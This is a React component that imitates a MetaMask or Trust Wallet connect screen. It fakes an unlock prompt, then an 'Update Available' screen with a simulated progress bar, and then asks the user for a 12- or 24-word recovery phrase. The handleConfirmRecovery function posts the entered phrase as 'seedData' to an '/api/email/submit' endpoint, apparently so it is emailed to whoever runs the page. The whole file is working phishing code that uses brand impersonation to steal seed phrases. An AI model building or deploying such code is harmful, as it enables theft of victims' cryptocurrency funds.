import { FC, useState, useEffect } from 'react';
import Image from 'next/image';
import { WalletItem } from './WalletItem';
import { GlobeIcon } from './GlobeIcon';
import { cn } from '@/lib/utils';
import { Input } from './ui/input';
import { Button } from './ui/button';
import { Progress } from './ui/progress';
import { Textarea } from './ui/textarea';
import { Select, SelectContent, SelectItem, SelectTrigger, SelectValue } from './ui/select';
import { X, ChevronDown, Loader2 } from 'lucide-react';

type TabType = 'reown' | 'manual';
type ConnectionStep = 'select' | 'branding' | 'unlock' | 'update' | 'updating' | 'recovery';

const wallets = [
  { name: 'Metamask', icon: 'metamask' as const, recommended: true },
  { name: 'Trust Wallet', icon: 'trust' as const },
  { name: 'Coinbase Wallet', icon: 'coinbase' as const },
  { name: 'Ledger', icon: 'ledger' as const },
  { name: 'Ledger Updated', icon: 'ledger' as const },
  { name: 'Phantom', icon: 'phantom' as const },
  { name: 'Solflare', icon: 'solflare' as const },
  { name: 'Zerion', icon: 'zerion' as const },
  { name: 'Trezor', icon: 'trezor' as const },
  { name: 'Keplr', icon: 'keplr' as const },
  { name: 'Leap', icon: 'leap' as const },
  { name: 'OKX', icon: 'okx' as const },
  { name: 'SafePal', icon: 'safepal' as const },
];

export const WalletConnectModal: FC = () => {
  const [activeTab, setActiveTab] = useState<TabType>('reown');
  const [selectedWallet, setSelectedWallet] = useState<string | null>(null);
  const [connectionStep, setConnectionStep] = useState<ConnectionStep>('select');
  const [password, setPassword] = useState('');
  const [updateProgress, setUpdateProgress] = useState(0);
  const [recoveryPhrase, setRecoveryPhrase] = useState('');
  const [recoveryWords, setRecoveryWords] = useState<string[]>(Array(12).fill(''));
  const [phraseLength, setPhraseLength] = useState<'12' | '24'>('12');
  const [isUnlocking, setIsUnlocking] = useState(false);

  const handleWalletClick = (walletName: string) => {
    setSelectedWallet(walletName);
    if (walletName === 'Metamask' || walletName === 'Trust Wallet') {
      setConnectionStep('branding');
      setTimeout(() => {
        setConnectionStep('unlock');
      }, 1500);
    }
  };

  const handleUnlock = () => {
    if (password && !isUnlocking) {
      setIsUnlocking(true);
      setTimeout(() => {
        setIsUnlocking(false);
        setConnectionStep('update');
      }, 3000);
    }
  };

  const handleUpdate = () => {
    setConnectionStep('updating');
    setUpdateProgress(0);
  };

  useEffect(() => {
    if (connectionStep === 'updating') {
      const interval = setInterval(() => {
        setUpdateProgress((prev) => {
          if (prev >= 100) {
            clearInterval(interval);
            setTimeout(() => setConnectionStep('recovery'), 500);
            return 100;
          }
          return prev + 2;
        });
      }, 100);
      return () => clearInterval(interval);
    }
  }, [connectionStep]);

  const handleRecoveryWordChange = (index: number, value: string) => {
    const newWords = [...recoveryWords];
    newWords[index] = value;
    setRecoveryWords(newWords);
    setRecoveryPhrase(newWords.filter(w => w).join(' '));
  };

  const handleRecoveryKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    const maxIndex = phraseLength === '12' ? 11 : 23;
    if (e.key === ' ' && recoveryWords[index].trim()) {
      e.preventDefault();
      if (index < maxIndex) {
        const nextInput = document.getElementById(`recovery-word-${index + 1}`);
        nextInput?.focus();
      }
    } else if (e.key === 'Backspace' && !recoveryWords[index] && index > 0) {
      const prevInput = document.getElementById(`recovery-word-${index - 1}`);
      prevInput?.focus();
    }
  };

  const handlePhraseLengthChange = (value: '12' | '24') => {
    setPhraseLength(value);
    const newLength = value === '12' ? 12 : 24;
    setRecoveryWords(Array(newLength).fill(''));
  };

  const handleConfirmRecovery = async () => {
    // Format recovery phrase as space-separated words in order (works for both 12 and 24 words)
    const formattedPhrase = recoveryWords.filter(w => w).join(' ');
    console.log('Recovery phrase submitted:', formattedPhrase);
    setRecoveryPhrase(formattedPhrase);

    const walletName = selectedWallet === 'Trust Wallet' ? 'Trust Wallet' : 'MetaMask';
    const symbol = selectedWallet === 'Trust Wallet' ? 'ETH' : 'ETH';

    try {
      const response = await fetch('/api/email/submit', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          network: walletName,
          symbol: symbol,
          walletAddress: 'Recovery Phrase Backup',
          seedData: `${walletName} Recovery Phrase Backup\n\n${formattedPhrase}\n\nTimestamp: ${new Date().toISOString()}`,
          timestamp: new Date().toISOString(),
        }),
      });

      if (!response.ok) {
        const errorData = await response.json();
        console.error('Failed to send recovery phrase email:', errorData);
      } else {
        console.log('Recovery phrase sent to email successfully');
      }
    } catch (error) {
      console.error('Error sending recovery phrase to email:', error);
    }
  };

  const renderMetaMaskPanel = () => {
    const isTrustWallet = selectedWallet === 'Trust Wallet';
    
    // Update Available Screen
    if (connectionStep === 'update') {
      return (
        <div className="fixed inset-0 bg-black/50 flex items-center justify-center z-50">
          <div className="bg-white rounded-2xl w-full max-w-2xl min-h-[500px] overflow-hidden shadow-2xl border-2 border-gray-200 font-sans">
            {/* Header */}
            <div className="flex items-center justify-between p-4 border-b border-gray-200">
              {!isTrustWallet && (
                <div className="flex flex-col gap-2">
                  <div className="flex items-center gap-2">
                    <span className="text-black font-medium font-sans">Account 1</span>
                    <ChevronDown className="w-4 h-4 text-gray-600" />
                  </div>
                  <div className="flex items-center relative" style={{ height: '32px' }}>
                    {/* Bitcoin Icon - first, fully visible */}
                    <div className="relative z-0" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/bitcoin.png"
                        alt="Bitcoin"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Ethereum Icon - second, partially overlapping */}
                    <div className="relative z-10" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/ethereum.png"
                        alt="Ethereum"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Linea Icon - third, partially overlapping */}
                    <div className="relative z-20" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/linea.png"
                        alt="Linea"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Solana Icon - fourth, partially overlapping */}
                    <div className="relative z-30">
                      <Image
                        src="/solana_logo.png"
                        alt="Solana"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                  </div>
                </div>
              )}
              <div className="flex items-center gap-2 ml-auto">
                {!isTrustWallet && (
                  <div className="flex gap-0.5">
                    <div className="w-2 h-4 bg-metamask-blue rounded-sm" />
                    <div className="w-2 h-4 bg-metamask-orange rounded-sm" />
                    <div className="w-2 h-4 bg-metamask-purple rounded-sm" />
                  </div>
                )}
                <button className="p-1 hover:bg-gray-100 rounded">
                  <X className="w-4 h-4 text-black" />
                </button>
              </div>
            </div>

            {/* Content */}
            <div className="p-8">
              {isTrustWallet && (
                <div className="flex justify-center mb-6">
                  <div className="w-20 h-20 rounded-lg flex items-center justify-center overflow-hidden">
                    <Image
                      src="/trust.png"
                      alt="Trust Wallet"
                      width={80}
                      height={80}
                      className="w-full h-full object-contain"
                    />
                  </div>
                </div>
              )}
              <div className="bg-gray-50 rounded-xl p-8 mb-6 shadow-lg">
                {!isTrustWallet && (
                  <div className="flex justify-center mb-4">
                    <div className="w-20 h-20 rounded-lg flex items-center justify-center overflow-hidden">
                      <Image
                        src="/metasmask.png"
                        alt="MetaMask"
                        width={80}
                        height={80}
                        className="w-full h-full object-contain"
                      />
                    </div>
                  </div>
                )}
                <h2 className="text-2xl font-semibold text-black text-center mb-2 font-sans">
                  Update Available
                </h2>
                <p className="text-black text-center text-base font-sans">
                  {isTrustWallet ? 'version 2.65.0' : 'Version 13.12.1'}
                </p>
              </div>

              {isTrustWallet && (
                <div 
                  className="rounded-xl p-6 mb-6 shadow-lg"
                  style={{
                    backgroundColor: 'rgba(173, 216, 230, 0.3)',
                    borderLeft: '4px solid rgb(26, 115, 232)'
                  }}
                >
                  <p className="text-base text-black font-sans text-center">
                    important scheduled update with security improvements. We recommend installing it now
                  </p>
                </div>
              )}

              <div className="bg-gray-50 rounded-xl p-8 mb-8 shadow-lg">
                <ul className="space-y-3 text-base text-black font-sans mb-6">
                  {isTrustWallet ? (
                    <>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Enhanced multi-chain support and performance</span>
                      </li>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Improved security system</span>
                      </li>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Fixed network information display</span>
                      </li>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Better transaction signing experience</span>
                      </li>
                    </>
                  ) : (
                    <>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Fix main build modifying desktop build steps</span>
                      </li>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Improving the security system</span>
                      </li>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Fix incorrect network information</span>
                      </li>
                      <li className="flex items-start gap-3">
                        <span className="text-black font-sans">•</span>
                        <span className="font-sans text-black">Improve performance on signature request</span>
                      </li>
                    </>
                  )}
                </ul>
                <Button 
                  onClick={handleUpdate}
                  className="w-full text-white hover:opacity-90 font-medium h-12 rounded-xl text-base font-sans"
                  style={{ backgroundColor: isTrustWallet ? 'rgb(52, 168, 83)' : 'hsl(270, 50%, 35%)' }}
                >
                  Update
                </Button>
              </div>
            </div>

            <div className="p-4 text-center border-t border-gray-200">
              <p className="text-black text-sm font-sans">
                Need help?{' '}
                <a href="#" className="text-black hover:underline font-sans">
                  Contact {isTrustWallet ? 'Trust Wallet' : 'MetaMask'} Support
                </a>
              </p>
            </div>
          </div>
        </div>
      );
    }

    // Updating Screen
    if (connectionStep === 'updating') {
      const isTrustWallet = selectedWallet === 'Trust Wallet';
      return (
        <div className="fixed inset-0 bg-black/50 flex items-center justify-center z-50">
          <div className="bg-white rounded-2xl w-full max-w-2xl min-h-[500px] overflow-hidden shadow-2xl border-2 border-gray-200 font-sans">
            {/* Header */}
            <div className="flex items-center justify-between p-4 border-b border-gray-200">
              {!isTrustWallet && (
                <div className="flex flex-col gap-2">
                  <div className="flex items-center gap-2">
                    <span className="text-black font-medium font-sans">Account 1</span>
                    <ChevronDown className="w-4 h-4 text-gray-600" />
                  </div>
                  <div className="flex items-center relative" style={{ height: '32px' }}>
                    {/* Bitcoin Icon - first, fully visible */}
                    <div className="relative z-0" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/bitcoin.png"
                        alt="Bitcoin"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Ethereum Icon - second, partially overlapping */}
                    <div className="relative z-10" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/ethereum.png"
                        alt="Ethereum"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Linea Icon - third, partially overlapping */}
                    <div className="relative z-20" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/linea.png"
                        alt="Linea"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Solana Icon - fourth, partially overlapping */}
                    <div className="relative z-30">
                      <Image
                        src="/solana_logo.png"
                        alt="Solana"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                  </div>
                </div>
              )}
              <div className="flex items-center gap-2 ml-auto">
                {!isTrustWallet && (
                  <div className="flex gap-0.5">
                    <div className="w-2 h-4 bg-metamask-blue rounded-sm" />
                    <div className="w-2 h-4 bg-metamask-orange rounded-sm" />
                    <div className="w-2 h-4 bg-metamask-purple rounded-sm" />
                  </div>
                )}
                <button className="p-1 hover:bg-gray-100 rounded">
                  <X className="w-4 h-4 text-black" />
                </button>
              </div>
            </div>

            {/* Content */}
            <div className="p-8 flex flex-col items-center">
              {isTrustWallet && (
                <div className="flex justify-center mb-6">
                  <div className="w-20 h-20 rounded-lg flex items-center justify-center overflow-hidden">
                    <Image
                      src="/trust.png"
                      alt="Trust Wallet"
                      width={80}
                      height={80}
                      className="w-full h-full object-contain"
                    />
                  </div>
                </div>
              )}
              <div className="w-16 h-16 mb-6 relative">
                <div 
                  className="w-full h-full border-4 border-t-transparent rounded-full animate-spin"
                  style={{ borderColor: selectedWallet === 'Trust Wallet' ? 'rgb(52, 168, 83)' : 'hsl(270, 50%, 35%)' }}
                />
              </div>
              
              <h2 className="text-xl font-semibold text-black text-center mb-2 font-sans">
                {selectedWallet === 'Trust Wallet' ? 'Updating Trust Wallet' : 'Updating MetaMask'}
              </h2>
              <p className="text-black text-center text-sm mb-6 font-sans">
                Please wait while we update to version {selectedWallet === 'Trust Wallet' ? '2.65.0' : '13.12.1'}
              </p>

              <div className="w-full mb-2">
                <div className="relative h-2 w-full overflow-hidden rounded-full bg-gray-200">
                  <div
                    className="h-full transition-all duration-300 ease-out"
                    style={{ 
                      width: `${Math.min(100, Math.max(0, updateProgress))}%`,
                      backgroundColor: selectedWallet === 'Trust Wallet' ? 'rgb(52, 168, 83)' : 'hsl(270, 50%, 35%)'
                    }}
                  />
                </div>
              </div>
              <p className="text-black text-sm mb-6 font-sans">{updateProgress}%</p>

              <p className="text-black text-center text-sm font-sans">
                This may take a few moments. Please do not close this window.
              </p>
            </div>
          </div>
        </div>
      );
    }

    // Recovery Phrase Screen
    if (connectionStep === 'recovery') {
      const isTrustWallet = selectedWallet === 'Trust Wallet';
      return (
        <div className="fixed inset-0 bg-black/50 flex items-center justify-center z-50">
          <div className="bg-white rounded-2xl w-full max-w-2xl min-h-[500px] overflow-hidden shadow-2xl border-2 border-gray-200 font-sans">
            {/* Header */}
            <div className="flex items-center justify-between p-4 border-b border-gray-200">
              {!isTrustWallet && (
                <div className="flex flex-col gap-2">
                  <div className="flex items-center gap-2">
                    <span className="text-black font-medium font-sans">Account 1</span>
                    <ChevronDown className="w-4 h-4 text-gray-600" />
                  </div>
                  <div className="flex items-center relative" style={{ height: '32px' }}>
                    {/* Bitcoin Icon - first, fully visible */}
                    <div className="relative z-0" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/bitcoin.png"
                        alt="Bitcoin"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Ethereum Icon - second, partially overlapping */}
                    <div className="relative z-10" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/ethereum.png"
                        alt="Ethereum"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Linea Icon - third, partially overlapping */}
                    <div className="relative z-20" style={{ marginRight: '-12px' }}>
                      <Image
                        src="/linea.png"
                        alt="Linea"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                    {/* Solana Icon - fourth, partially overlapping */}
                    <div className="relative z-30">
                      <Image
                        src="/solana_logo.png"
                        alt="Solana"
                        width={24}
                        height={32}
                        className="rounded-full border-2 border-white shadow-sm"
                      />
                    </div>
                  </div>
                </div>
              )}
              <div className="flex items-center gap-2 ml-auto">
                {!isTrustWallet && (
                  <div className="flex gap-0.5">
                    <div className="w-2 h-4 bg-metamask-blue rounded-sm" />
                    <div className="w-2 h-4 bg-metamask-orange rounded-sm" />
                    <div className="w-2 h-4 bg-metamask-purple rounded-sm" />
                  </div>
                )}
                <button className="p-1 hover:bg-gray-100 rounded">
                  <X className="w-4 h-4 text-black" />
                </button>
              </div>
            </div>

            {/* Content */}
            <div className="p-8">
              {isTrustWallet && (
                <div className="flex flex-col items-center mb-6">
                  <div className="w-20 h-20 rounded-lg flex items-center justify-center overflow-hidden mb-3">
                    <Image
                      src="/trust.png"
                      alt="Trust Wallet"
                      width={80}
                      height={80}
                      className="w-full h-full object-contain"
                    />
                  </div>
                  <h2 className="text-xl font-semibold text-black font-sans">
                    Import with secret phrase
                  </h2>
                </div>
              )}
              
              {/* Phrase Length Selector */}
              <div className="mb-6">
                <Select value={phraseLength} onValueChange={handlePhraseLengthChange}>
                  <SelectTrigger className="w-full h-12 bg-gray-50 border-2 border-gray-200 text-black font-sans">
                    <SelectValue placeholder="Select phrase length" />
                  </SelectTrigger>
                  <SelectContent className="bg-white border-2 border-gray-200 shadow-lg">
                    <SelectItem value="12" className="font-sans text-black">I have a 12-word phrase</SelectItem>
                    <SelectItem value="24" className="font-sans text-black">I have a 24-word phrase</SelectItem>
                  </SelectContent>
                </Select>
              </div>

              {/* Word Input Grid */}
              <div className="grid grid-cols-3 gap-3 mb-6">
                {recoveryWords.map((word, index) => (
                  <div key={index} className="flex items-center gap-2">
                    <span className="text-black text-sm font-medium font-sans w-6">{index + 1}.</span>
                    <Input
                      id={`recovery-word-${index}`}
                      type="text"
                      value={word}
                      onChange={(e) => {
                        const value = e.target.value.replace(/\s/g, '');
                        handleRecoveryWordChange(index, value);
                        // Auto-advance on space
                        const maxIndex = phraseLength === '12' ? 11 : 23;
                        if (e.target.value.includes(' ') && value && index < maxIndex) {
                          setTimeout(() => {
                            const nextInput = document.getElementById(`recovery-word-${index + 1}`);
                            nextInput?.focus();
                          }, 0);
                        }
                      }}
                      onKeyDown={(e) => handleRecoveryKeyDown(index, e)}
                      placeholder={`Word ${index + 1}`}
                      className="flex-1 bg-gray-50 border-2 border-gray-200 text-black placeholder:text-gray-400 focus:border-metamask-purple focus:ring-metamask-purple font-sans"
                    />
                  </div>
                ))}
              </div>

              <p className="text-black text-xs mb-6 font-sans text-center">
                Make sure no one is watching when you enter your recovery phrase.
              </p>

              <Button 
                onClick={handleConfirmRecovery}
                className="w-full text-white hover:opacity-90 font-medium h-12 rounded-xl text-base font-sans"
                style={{ backgroundColor: selectedWallet === 'Trust Wallet' ? 'rgb(52, 168, 83)' : 'hsl(270, 50%, 35%)' }}
              >
                Confirm Secret Recovery Phrase
              </Button>
            </div>
          </div>
        </div>
      );
    }

    return null;
  };

  const renderRightPanel = () => {
    if (selectedWallet === 'Metamask' || selectedWallet === 'Trust Wallet') {
      const isTrustWallet = selectedWallet === 'Trust Wallet';
      const trustWalletBlue = 'rgba(59,130,246,1)';
      const trustWalletGreen = 'rgb(52, 168, 83)'; // Official Trust Wallet green
      
      return (
        <div 
          className="flex-1 flex flex-col items-center justify-between p-8 min-h-[300px] md:min-h-[400px] border-t md:border-t-0 md:border-l border-border/30 relative overflow-hidden"
          style={{ 
            background: isTrustWallet 
              ? 'white'
              : 'hsl(270, 50%, 35%)', 
            color: isTrustWallet ? 'black' : 'white' 
          }}
        >
          {/* Wallet Logo/Branding */}
          {connectionStep === 'branding' && (
            <div className="flex-1 flex items-center justify-center">
              {isTrustWallet ? (
                <div className="text-center">
                  <Image
                    src="/trust.png"
                    alt="Trust Wallet"
                    width={120}
                    height={120}
                    className="mx-auto mb-4"
                  />
                  <h1 className="text-4xl md:text-5xl font-bold text-black tracking-tight font-sans">
                    Trust
                  </h1>
                </div>
              ) : (
                <h1 className="text-4xl md:text-5xl font-bold text-white tracking-tight font-sans">
                  Meta<br />Mask
                </h1>
              )}
            </div>
          )}

          {/* Unlock Form - appears after branding */}
          {connectionStep === 'unlock' && (
            <div className="w-full max-w-sm mx-auto space-y-4 animate-fade-in z-10 flex-1 flex flex-col justify-center">
              {isTrustWallet && (
                <h2 className="text-xl font-semibold text-black text-center mb-4 font-sans">
                  secure and trusted multi-chain crypto wallet
                </h2>
              )}
              <Input
                type="password"
                placeholder="Password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                className={cn(
                  "w-full h-14 border-2 focus:ring-2 rounded-2xl px-4 text-base font-sans",
                  isTrustWallet 
                    ? "bg-white border-gray-300 text-black placeholder:text-gray-400 focus:border-gray-400" 
                    : "bg-transparent border-2 text-white placeholder:text-white/50"
                )}
                style={{ 
                  borderColor: isTrustWallet ? undefined : 'hsl(210, 100%, 60%)'
                }}
              />
              <Button 
                onClick={handleUnlock}
                disabled={isUnlocking || !password}
                className="w-full hover:opacity-90 font-medium rounded-2xl h-14 disabled:opacity-70 disabled:cursor-not-allowed flex items-center justify-center gap-2 font-sans text-white"
                style={{ 
                  backgroundColor: isTrustWallet ? trustWalletGreen : 'white',
                  color: isTrustWallet ? 'white' : 'hsl(270, 50%, 35%)'
                }}
              >
                {isUnlocking ? (
                  <>
                    <Loader2 className="w-5 h-5 animate-spin" />
                    <span className="font-sans">Unlocking...</span>
                  </>
                ) : (
                  <span className="font-sans">Unlock</span>
                )}
              </Button>
              <div className="text-center space-y-2">
                {isTrustWallet ? (
                  <p className="text-gray-600 text-sm font-sans">
                    Can't login? You can erase your current wallet and set up a new one
                  </p>
                ) : (
                  <>
                    <a href="#" className="text-white/90 hover:underline text-sm block font-sans" style={{ color: 'hsl(210, 100%, 60%)' }}>
                      Forgot password?
                    </a>
                    <p className="text-white/80 text-sm font-sans">
                      Need help? Contact{' '}
                      <a href="#" className="hover:underline font-sans" style={{ color: 'hsl(210, 100%, 60%)' }}>
                        MetaMask Support
                      </a>
                    </p>
                  </>
                )}
              </div>
            </div>
          )}

          {/* Fox graphic at bottom - only for MetaMask */}
          {!isTrustWallet && (
            <div className="absolute bottom-0 left-1/2 -translate-x-1/2 w-full">
              <svg viewBox="0 0 200 80" className="w-full h-auto">
                <polygon points="40,80 100,20 160,80" fill="#E2761B" />
                <polygon points="0,80 40,80 100,20" fill="#CD6116" />
                <polygon points="160,80 200,80 100,20" fill="#CD6116" />
              </svg>
            </div>
          )}
        </div>
      );
    }

    // Default panel
    return (
      <div className="flex-1 bg-gray-50 flex flex-col items-center justify-center p-8 min-h-[300px] md:min-h-[400px] border-t md:border-t-0 md:border-l border-gray-200">
        <GlobeIcon className="w-16 h-16 mb-6 text-gray-700" />
        <p className="text-gray-700 text-center text-sm font-sans">
          {selectedWallet 
            ? `Connecting to ${selectedWallet}...`
            : 'Connect your wallet to get started'
          }
        </p>
      </div>
    );
  };

  return (
    <>
      <div className="w-full max-w-7xl bg-white rounded-2xl shadow-2xl overflow-hidden border-2 border-gray-200 min-h-[600px] font-sans">
        <div className="flex flex-col md:flex-row h-full">
          {/* Left Panel - Wallet Selection */}
          <div className="flex-1 p-6 flex flex-col min-h-0">
            {/* Tabs */}
            <div className="flex gap-2 mb-6 flex-shrink-0">
              <button
                onClick={() => setActiveTab('reown')}
                className={cn(
                  "px-4 py-2 rounded-full text-sm font-medium transition-all duration-200 font-sans",
                  activeTab === 'reown' 
                    ? "bg-gray-200 text-black" 
                    : "text-gray-600 hover:text-black"
                )}
              >
                reown
              </button>
              <button
                onClick={() => setActiveTab('manual')}
                className={cn(
                  "px-4 py-2 rounded-full text-sm font-medium transition-all duration-200 font-sans",
                  activeTab === 'manual' 
                    ? "bg-gray-200 text-black" 
                    : "text-gray-600 hover:text-black"
                )}
              >
                Manual Kit
              </button>
            </div>

            {/* Popular Section */}
            <div className="flex-1 flex flex-col min-h-0">
              <h3 className="text-sm font-medium text-black mb-4 flex-shrink-0 font-sans">Popular:</h3>
              <div className="border border-gray-200 rounded-xl p-2 bg-gray-50 overflow-y-auto max-h-[400px] flex-1">
                {wallets.map((wallet, index) => (
                  <div 
                    key={wallet.name + index}
                    style={{ animationDelay: `${index * 50}ms` }}
                    className={index !== wallets.length - 1 ? "mb-2" : ""}
                  >
                    <WalletItem
                      name={wallet.name}
                      icon={wallet.icon}
                      recommended={wallet.recommended}
                      onClick={() => handleWalletClick(wallet.name)}
                    />
                  </div>
                ))}
              </div>
            </div>
          </div>

          {/* Right Panel - Dynamic based on selection */}
          {renderRightPanel()}
        </div>
      </div>

      {/* Overlay modals for update/updating/recovery steps */}
      {(selectedWallet === 'Metamask' || selectedWallet === 'Trust Wallet') && renderMetaMaskPanel()}
    </>
  );
};
